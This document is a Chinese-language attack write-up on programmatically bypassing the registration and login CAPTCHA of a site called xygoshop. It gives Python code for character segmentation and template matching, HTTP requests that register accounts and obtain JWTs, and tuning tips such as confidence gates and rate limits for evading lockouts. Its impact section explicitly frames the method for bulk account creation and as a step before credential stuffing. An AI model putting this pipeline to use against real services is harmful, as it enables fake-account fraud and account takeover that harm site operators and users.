# xygoshop 注册/登录图形验证码程序化绕过（4 字深色分组切字 + Bold 模板 IoU 门控）

## 结论

`/api/v1/auth/captcha` 下发 4 位字符的 PNG（base64 data-uri），`token` 与服务端会话绑定，
但字符集固定、干扰极轻、**没有扭曲/粘连**，用「按深色像素分组切字 → 与粗体字库模板算 IoU」
即可 4/4 命中。识别结果在同一 token 上注册/登录都是一次通过：

- 注册：`POST /api/v1/auth/register` → 200，真实开出账号（id 自增，无邮箱验证）
- 登录：`POST /api/v1/auth/login` → 200 + `access_token`（JWT，HS256）

前端验证码对自动化不设防，攻击者可无人工批量开号、把撞库速率提升到验证码不再是瓶颈。

## 前置

- `requests.Session`（token 与 Cookie 必须同一个会话）
- PIL / Pillow，本机一套 36×N 粗体字符模板（A-Z0-9，可由目标站自身历史验证码采样生成）
- 全局限速 3–5 req/s；每次最多一次提交，弱置信直接丢弃重取（服务端对错误码也计数）

## 复现步骤

1. 取码（同会话）：

```python
r = s.get("https://TARGET/api/v1/auth/captcha", timeout=10)
j = r.json()                       # {"image":"data:image/png;base64,...","token":"...","required":true}
token = j["token"]
img = Image.open(BytesIO(base64.b64decode(j["image"].split(",", 1)[1]))).convert("L")
```

2. 切字 + 打分（核心判别力来自「深色像素列投影的连续分组」，不是整体 OCR）：

```python
# 二值化：深色取 1；按列统计深色像素数，连续 > 阈值的列区间即为一个字符块
bw = [[1 if px < 110 else 0 for px in row] for row in pixel_rows(img)]
cols = [sum(r[c] for r in bw) for c in range(img.width)]
segments = group_contiguous(c for c, v in enumerate(cols) if v >= 1)   # 得到 4 个 box
assert len(segments) == 4

ans, gate = "", True
for box in segments:
    crop = img.crop(box)
    scores = sorted(((iou(crop, tpl), ch) for ch, tpl in TEMPLATES.items()), reverse=True)
    top1, top2 = scores[0][0], scores[1][0]
    if top1 < 0.78 or (top1 - top2) < 0.02:      # 实测门限：top1>=0.78 且 margin>=0.02
        gate = False; break
    ans += scores[0][1]
if not gate:
    continue                                      # 丢弃重取，不浪费提交
```

实测打分样例（B9P2）：`B:0.861/0.028 9:0.866/0.105 P:0.911/0.095 2:0.879/0.096 GATE PASS`。

3. 注册（同一会话、同一 token）：

```http
POST /api/v1/auth/register HTTP/1.1
Host: TARGET
Content-Type: application/json

{"username":"hxqxvocdbu","email":"hxqxvocdbu@example.com","password":"HxqTest!2026",
 "captcha_token":"7b4b75cbc66a9be3","captcha_answer":"B9P2"}
```

→ `200 {"username":"hxqxvocdbu","id":694,"role":"user","status":"active"}`

4. 登录侧同链复用：

```http
GET /api/v1/auth/captcha → <同第 2 步识别>
POST /api/v1/auth/login
{"username":"<user>","password":"<pass>","captcha_token":"<token>","captcha_answer":"<answer>"}
```

→ `200 {"access_token":"eyJhbGciOiJIUzI1NiIs...","token_type":"bearer","user":{...}}`

## 判据

- 门控必须成立（4 段全部 top1 ≥0.78 且 margin ≥0.02）才提交；首轮即 200 即识别链有效。
- 注册成功判据是响应带自增 `id` 且 `status=active`（不是「success」字样）。
- 登录成功判据是响应含 `access_token` 且 `token_type=bearer`。
- 复现性判据：连续 ≥3 轮独立取码都一次通过，排除运气。

## 失败时常见原因

- 没带 Cookie / 换了新 Session：token 与会话绑定，必然「验证码错误」。
- 提交前又调了一次 captcha：旧 token 作废。
- 整体送进 ddddocr 之类通用 OCR：4 字短码在深色分组法上更准；通用模型对同类小字符集也能用，但要有 margin 门控兜底。
- 一次失败后原 token 复用：服务端判错即失效，必须重取。
- 表单编码发 body → 422；这里要求 `application/json`。
- 不传码 → 400 `需要验证码，请完成验证码验证`，可用来确认该接口确实启用验证码。
- 超过 5 req/s → 429/连接重置，降速到 3 req/s。

## 影响与用法

- 批量开号：每账号一套「取码→识别→注册」，40 s 内可开一批；账号无邮箱验证，直接可登录拿 JWT。
- 撞库前置：拿到用户名清单后，登录侧同样自动过码，速率只受 3–5 req/s 限制。
- 若目标后续加字粘连/旋转，把模板 IoU 换成 ddddocr + 门控，其余流程不变。

## 证伪条件

- 若同一识别串在同一 token 上被拒、且人工核对确认字符正确 → token 绑定/一次性假设不成立，需重查会话。
- 若连续 5 轮首轮识别提交成功率 <50% → 认「已加干扰」，退化为人工/更强模型。
